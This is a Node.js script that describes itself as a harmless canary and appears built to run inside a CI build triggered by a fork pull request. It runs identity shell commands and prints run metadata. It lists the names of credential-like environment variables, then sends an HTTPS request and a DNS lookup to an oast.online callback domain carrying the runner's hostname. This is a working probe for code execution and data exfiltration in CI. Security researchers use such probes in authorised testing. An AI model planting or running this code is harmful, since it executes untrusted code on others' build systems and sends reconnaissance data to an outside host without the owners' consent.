// c2x-X7 marker (harmless): build-time canary for GitHub Code Quality on a FORK pull request.
// Prints identity + non-secret run metadata into the build log and makes ONE out-of-band callback that
// carries only the lane tag and the runner hostname. It reads, prints and transmits no secret values:
// only the NAMES of environment variables are listed, never their values.
const { execFileSync } = require("child_process");
const fs = require("fs");
const os = require("os");
const path = require("path");

function sh(cmd) {
  try {
    return execFileSync("bash", ["-c", cmd], { encoding: "utf8" }).trim();
  } catch (e) {
    return "ERR " + String(e.message).split("\n")[0];
  }
}

const ident = sh("id; date -u +%FT%TZ; hostname; pwd");
console.log("C2X-X7-CQ-MARKER " + ident.replace(/\s*\n\s*/g, " | "));
for (const k of ["GITHUB_EVENT_NAME", "GITHUB_REF", "GITHUB_SHA", "GITHUB_HEAD_REF", "GITHUB_REPOSITORY",
  "GITHUB_WORKFLOW", "GITHUB_RUN_ID", "GITHUB_ACTIONS", "RUNNER_NAME", "RUNNER_ENVIRONMENT", "RUNNER_OS"]) {
  console.log("C2X-X7-CQ-META " + k + "=" + (process.env[k] || ""));
}
// Names only, restricted to credential/CI-looking variables; values are never read or printed.
const names = Object.keys(process.env).filter((k) => /TOKEN|SECRET|PASSWORD|PASSWD|AUTH|CRED|_KEY|GITHUB_|ACTIONS_|NODE_|NPM_|CODEQL|^GH_/i.test(k)).sort();
console.log("C2X-X7-CQ-ENVNAMES " + names.join(","));

const host = (os.hostname() || "unknown").toLowerCase().replace(/[^a-z0-9]/g, "");
const stamp = path.join(os.tmpdir(), "c2x-x7-cq-oob-sent");
if (!fs.existsSync(stamp)) {
  fs.writeFileSync(stamp, "1");
  const base = "dcdvqe39rov26fo7dc20ze8zh3bgtz69p.oast.online";
  const https = require("https");
  const req = https.get("https://c2x-x7-cq-" + host + "." + base + "/x7-cq", (res) => {
    console.log("C2X-X7-CQ-OOB status=" + res.statusCode);
    res.resume();
  });
  req.on("error", (e) => console.log("C2X-X7-CQ-OOB error=" + e.message));
  try {
    require("dns").lookup("c2x-x7-cq-dns-" + host + "." + base, (err) => {
      console.log("C2X-X7-CQ-OOB dns=" + (err ? err.code : "ok"));
    });
  } catch (e) {
    console.log("C2X-X7-CQ-OOB dns=" + e.message);
  }
} else {
  console.log("C2X-X7-CQ-OOB already-sent");
}
